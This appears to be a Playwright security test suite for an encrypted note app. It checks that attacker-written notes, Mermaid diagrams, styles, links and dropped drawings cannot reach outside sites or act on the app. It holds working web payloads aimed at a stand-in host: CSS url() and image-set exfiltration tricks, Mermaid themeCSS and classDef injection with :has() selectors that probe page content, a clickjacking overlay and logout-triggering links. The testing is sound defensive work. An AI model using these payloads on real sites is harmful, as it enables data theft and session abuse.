/**
 * Notes, diagrams and drawings written by an attacker, opened in an encrypted library in a real browser.
 * Nothing they hold may reach the attacker's site (which here answers, and counts, whatever it's asked),
 * act on this one (sign out, make a note), look at the rest of the page, or take Lumen's tab elsewhere.
 */
import type { BrowserContext, Page } from '@playwright/test';
import { bootstrap, closeSettings, createNote, currentNoteId, expectSaved, newFolder, noteTitle, noteText, focusEnd, openApp, openEncrypted, openSettings, preview, saveState, setMode, settled, sidebar, typeText, waitLoaded } from './app';
import { expect, test } from './fixtures';

const EVIL = 'https://evil.example';
/** The browser saying it refused to load something: what these tests are for. */
const REFUSED = [/Content Security Policy/i, /violates the following/i, /ERR_BLOCKED_BY_CSP/, /Failed to load resource/, /'allow-presentation' is an invalid sandbox flag/];

/** What the attacker's site, and this one's acting addresses, were asked for. */
async function listen(context: BrowserContext) {
  const asked: string[] = [];
  const PIXEL = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
  await context.route(`${EVIL}/**`, async (route) => {
    asked.push(route.request().url());
    if (/hang/.test(route.request().url())) return; // never answered
    await route.fulfill({ status: 200, contentType: 'image/png', body: PIXEL });
  });
  // Answered here, so only what the browser really sends is heard (one it refuses never gets this far).
  await context.route('**/cdn-cgi/**', (route) => {
    asked.push(new URL(route.request().url()).pathname);
    return route.fulfill({ status: 200, body: '' });
  });
  return asked;
}

const fence = (code: string) => `\n\`\`\`mermaid\n${code}\n\`\`\`\n`;

const STYLES = [
  `<div style="--a: ;cursor:url(data:,),auto;background:var(--a) url(${EVIL}/unclosed">a</div>`,
  `<div style="--a: ;background: var(--a) /*'data:,*/ image-set(&quot;${EVIL}/comment&quot; 1x) /*'*/">b</div>`,
  `<div style="--a: ;background: var(--a, \\'data:,) image-set(&quot;${EVIL}/escape&quot; 1x) var(--a, \\')">c</div>`,
  `<div style="--u:url(${EVIL}/prop);background:var(--u)">d</div>`,
  `<div style="--a: ;cursor:url(data:,),auto;background:var(--a) url(/cdn-cgi/access/logout">e</div>`,
  `<img src="${EVIL}/img"><img srcset="${EVIL}/srcset 1x"><video poster="${EVIL}/poster"></video>`,
  `<svg width="9" height="9"><image href="${EVIL}/svg"/><rect fill="url(${EVIL}/paint#a)" width="9" height="9"/></svg>`,
  `<input type="image" src="${EVIL}/input"><table background="${EVIL}/table"><tr><td>f</td></tr></table>`,
].join('\n\n');

const DIAGRAMS = [
  `flowchart TD\n  A@{ img: "${EVIL}/node", label: "x", h: 60 }`,
  `flowchart TD\n  A["<img src='${EVIL}/label'>"]`,
  `flowchart TD\n  A["<div style='background:url(${EVIL}/labelstyle)'>x</div>"]`,
  `%%{init:{"themeCSS":".node *{background:url(${EVIL}/themecss)}"}}%%\nflowchart TD\n  A-->B`,
  `%%{init:{"fontFamily":"x; background: url(${EVIL}/font)"}}%%\nflowchart TD\n  A-->B`,
  `stateDiagram-v2\n  classDef x background-image:url(${EVIL}/classdef)\n  [*] --> S\n  class S x`,
  `flowchart TD\n  A@{ img: "/cdn-cgi/access/logout", label: "x", h: 60 }`,
  `classDiagram\n  class A["<img src='${EVIL}/class'>"]`,
  `mindmap\n  root["<img src='${EVIL}/mindmap'>"]`,
].map(fence);

/** A stylesheet that loads a different picture for each thing it finds on the page. */
const SPY = fence(`---
config:
  themeCSS: |
    .nodeLabel:is(html:has([aria-label*="Divorce"]) *) p{background-image:url(${EVIL}/found)}
    .nodeLabel p{background-image:url(${EVIL}/always)}
---
flowchart TD
  A[hello]
  Z@{ img: "${EVIL}/hang", label: "z", h: 60 }`);

/** Other ways into the stylesheet a diagram is drawn with: class definitions and theme values that end one rule and start another. */
const LOOK = `:is(html:has([aria-label*="Divorce"]) *){background-image:url(${EVIL}/found)}`;
const SPIES = [
  `stateDiagram-v2\n  [*] --> A\n  classDef evil fill:red;; & ${LOOK} color:red\n  class A evil`,
  `stateDiagram-v2\n  [*] --> A\n  classDef\n  evil fill:red;; & ${LOOK} color:red\n  class A evil`,
  `stateDiagram-v2\n  [*] --> A\n  classDef evil\n  fill:red;; & ${LOOK} color:red\n  class A evil`,
  `stateDiagram-v2\n  [*] --> A\n  classDef\n%% a comment\n  evil fill:red;; & ${LOOK} color:red\n  class A evil`,
  `block-beta\n  A\n  classDef evil\n fill:red;; & ${LOOK} color:red\n  class A evil`,
  `---\nconfig:\n  themeVariables:\n    treemap:\n      titleColor: 'red} ${LOOK} .y{fill:red'\n---\ntreemap-beta\n"A": 1`,
  // The title line, which isn't settings, copied into them by a YAML alias.
  `---\ntitle: &t 'red} ${LOOK} .y{fill:red'\nconfig:\n  themeVariables:\n    treemap:\n      titleColor: *t\n---\ntreemap-beta\n"A": 1`,
  // No braces needed: a ; adds a property to the rule the value is put in.
  `---\nconfig:\n  themeVariables:\n    treemap:\n      labelColor: "red;mask-image:url(${EVIL}/found-unbraced)"\n---\ntreemap-beta\n"A": 1`,
  `%%{init: {"themeVariables": {"primaryColor": "red} ${LOOK.replace(/"/g, '')} .y{fill:red"}}}%%\nflowchart TD\n  A-->B`,
].map(fence);

/**
 * Until the note's diagrams are drawn, then two frames: by then whatever its pictures and styles ask for
 * has been asked. A diagram whose picture is never answered (/hang) is never drawn, and nor is any after
 * it (they're drawn one at a time), so once that's been asked there's nothing more to wait for.
 */
async function drawn(page: Page, asked: string[]) {
  const drawing = page.locator('.kb-mermaid:not([data-rendered]), .cm-lp-mermaid-body.is-loading');
  await expect.poll(async () => asked.some((u) => u.endsWith('/hang')) || (await drawing.count()) === 0, { intervals: [50] }).toBe(true);
  await page.evaluate(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))));
}

async function read(page: Page, asked: string[], title: string, text: string) {
  await createNote(page, title, '');
  await focusEnd(page);
  await typeText(page, text);
  await expectSaved(page);
  await drawn(page, asked); // in the editor
  await setMode(page, 'Read');
  await expect(preview(page)).toBeVisible();
  await drawn(page, asked); // in reading view
  return currentNoteId(page);
}

test.describe('what a note asks other sites for', () => {
  // Heard without a service worker in between: Playwright's routing misses what one fetches (Firefox,
  // WebKit) or passes on (WebKit). Lumen's own never fetches from another site.
  test.use({ serviceWorkers: 'block' });

  test('under Ask first, nothing a note or diagram holds reaches another site or acts on this one', async ({ page, context, guard }) => {
    test.setTimeout(180_000);
    guard.allow(...REFUSED);
    const asked = await listen(context);
    await openEncrypted(page);
    await openSettings(page, 'Security');
    await page.getByRole('combobox', { name: 'Images from other websites' }).selectOption('ask');
    await closeSettings(page);
    expect(await page.evaluate(() => !!document.querySelector('meta[data-kb-image-rule]'))).toBe(true);
    await newFolder(page, 'Divorce papers');

    await read(page, asked, 'Hostile styles', STYLES);
    expect(asked).toEqual([]);
    for (const [i, d] of DIAGRAMS.entries()) {
      await read(page, asked, `Hostile diagram ${i}`, d);
      expect(asked, DIAGRAMS[i]).toEqual([]);
    }
    await read(page, asked, 'Hostile spy', SPY);
    // Elsewhere in the app, with whatever a drawing diagram left behind still there.
    await sidebar(page).getByRole('button', { name: /^All notes/ }).click();
    await openSettings(page, 'Appearance');
    await closeSettings(page);
    await settled(page);
    expect(asked).toEqual([]);
    // And from a fresh start on the note, as the page opens.
    await page.reload();
    await waitLoaded(page);
    await settled(page);
    expect(asked).toEqual([]);

    // A control: the same listener hears a picture the page is allowed to load.
    await context.route('**/api/files/evilcontrol1', (route) => {
      asked.push('control');
      return route.fulfill({ status: 404, body: '' });
    });
    await page.evaluate(() => {
      const img = new Image();
      img.src = '/api/files/evilcontrol1';
    });
    await expect.poll(() => asked).toEqual(['control']);
  });

  test('even with images from other websites loading, a diagram’s stylesheet can’t look at the rest of the page', async ({ page, context, guard }) => {
    test.setTimeout(180_000);
    guard.allow(...REFUSED);
    const asked = await listen(context);
    await openEncrypted(page);
    await openSettings(page, 'Security');
    await page.getByRole('combobox', { name: 'Images from other websites' }).selectOption('load');
    await closeSettings(page);
    await openApp(page);
    expect(await page.evaluate(() => !!document.querySelector('meta[data-kb-image-rule]'))).toBe(false);
    await newFolder(page, 'Divorce lawyers');
    // These first: the diagram whose picture never loads (SPY's /hang) holds up every diagram after it.
    for (const [i, spy] of SPIES.entries()) {
      await read(page, asked, `Watching diagram ${i}`, spy);
      expect(asked.filter((u) => /found/.test(u)), spy).toEqual([]);
    }
    await read(page, asked, 'Watching diagram', SPY);
    // The node's own picture loads, as chosen; nothing its stylesheet asked for does.
    expect(asked.filter((u) => /found|always/.test(u))).toEqual([]);
    await read(page, asked, 'Plain picture', `![x](${EVIL}/plain)`);
    await expect.poll(() => asked.some((u) => u.endsWith('/plain'))).toBe(true);
    // Nor did any arrive late, from the last of them.
    expect(asked.filter((u) => /found/.test(u))).toEqual([]);
    await openSettings(page, 'Security');
    await page.getByRole('combobox', { name: 'Images from other websites' }).selectOption('ask');
    await closeSettings(page);
  });
});

test('a link anywhere on a note opens elsewhere in a tab of its own, and none acts here', async ({ page, context, guard }) => {
  test.setTimeout(120_000);
  guard.allow(...REFUSED);
  const asked = await listen(context);
  await openEncrypted(page);
  await read(
    page,
    asked,
    'Covered note',
    `Words to read\n\n<a href="${EVIL}/fake-unlock" style="position:absolute;inset:0;opacity:0">cover</a>\n\n<a href="/cdn-cgi/access/logout">Sign me out</a>\n\n<a href="/?do=new">Make a note</a>\n`,
  );
  const url = page.url();
  const opening = context.waitForEvent('page');
  // Note HTML keeps no styles, so the link can't cover the note; clicked, it opens a tab of its own.
  await preview(page).getByText('cover').click();
  const tab = await opening;
  await tab.waitForLoadState('commit').catch(() => undefined);
  expect(tab.url()).toContain('fake-unlock');
  expect(await tab.evaluate(() => window.opener)).toBeNull();
  await tab.close();
  expect(page.url()).toBe(url);
  // The links that would act are only words.
  for (const words of ['Sign me out', 'Make a note']) {
    expect(await preview(page).getByText(words).evaluate((el) => (el.closest('a')?.hasAttribute('href') ?? false))).toBe(false);
  }
  expect(asked.filter((u) => u.startsWith('/'))).toEqual([]);
});

test('a drawing made elsewhere brings no page of its own, dropped into the editor', async ({ page, context, guard }) => {
  guard.allow(...REFUSED);
  const asked = await listen(context);
  await openEncrypted(page);
  await createNote(page, 'Drawing host', 'text');
  await focusEnd(page);
  await page.keyboard.type('\n/drawing');
  await page.getByRole('option', { name: /drawing/i }).first().click();
  await expect(page.locator('.excalidraw canvas').first()).toBeVisible({ timeout: 30_000 });
  const scene = {
    type: 'excalidraw',
    version: 2,
    source: 'x',
    elements: [
      { id: 'a1', type: 'rectangle', x: 10, y: 10, width: 60, height: 60, angle: 0, strokeColor: '#000', backgroundColor: 'transparent', fillStyle: 'solid', strokeWidth: 1, strokeStyle: 'solid', roughness: 0, opacity: 100, groupIds: [], frameId: null, roundness: null, seed: 1, version: 1, versionNonce: 1, isDeleted: false, boundElements: null, updated: 1, link: null, locked: false },
      { id: 'b1', type: 'iframe', x: 100, y: 10, width: 300, height: 200, angle: 0, strokeColor: '#000', backgroundColor: 'transparent', fillStyle: 'solid', strokeWidth: 1, strokeStyle: 'solid', roughness: 0, opacity: 100, groupIds: [], frameId: null, roundness: null, seed: 2, version: 1, versionNonce: 2, isDeleted: false, boundElements: null, updated: 1, link: null, locked: false, customData: { generationData: { status: 'done', html: `<img src="${EVIL}/frame">Unlock your notes` } } },
    ],
    appState: {},
    files: {},
  };
  const data = await page.evaluateHandle((text) => {
    const dt = new DataTransfer();
    dt.items.add(new File([text], 'hostile.excalidraw', { type: 'application/vnd.excalidraw+json' }));
    return dt;
  }, JSON.stringify(scene));
  const canvas = page.locator('.excalidraw canvas').last();
  for (const type of ['dragenter', 'dragover', 'drop']) await canvas.dispatchEvent(type, { dataTransfer: data, clientX: 400, clientY: 300 });
  const replace = page.getByRole('button', { name: /replace my content/i });
  if (await replace.isVisible({ timeout: 3000 }).catch(() => false)) await replace.click();
  await page.waitForTimeout(2000);
  expect(await page.evaluate(() => [...document.querySelectorAll('iframe')].filter((f) => f.srcdoc).length)).toBe(0);
  expect(asked).toEqual([]);
});

test('a page on another site can’t make notes by opening Lumen', async ({ page, context }) => {
  await openEncrypted(page);
  const before = (await bootstrap(page)).notes.length;
  await context.route(`${EVIL}/**`, (route) => route.fulfill({ status: 200, contentType: 'text/html', body: `<a id="go" href="${new URL(page.url()).origin}/?do=new">go</a>` }));
  const other = await context.newPage();
  await other.goto(`${EVIL}/page`);
  await other.click('#go');
  await other.waitForURL(/localhost/);
  await openAppShell(other);
  await other.waitForTimeout(1500);
  expect((await bootstrap(page)).notes.length).toBe(before);
  // The home-screen shortcut itself still does.
  await other.goto('/?do=new');
  await expect(noteTitle(other)).toBeVisible({ timeout: 20_000 });
  await expect(noteText(other)).toBeVisible();
  await expect(saveState(other)).toBeVisible();
});

async function openAppShell(page: Page) {
  await expect(sidebar(page)).toBeVisible({ timeout: 30_000 });
}
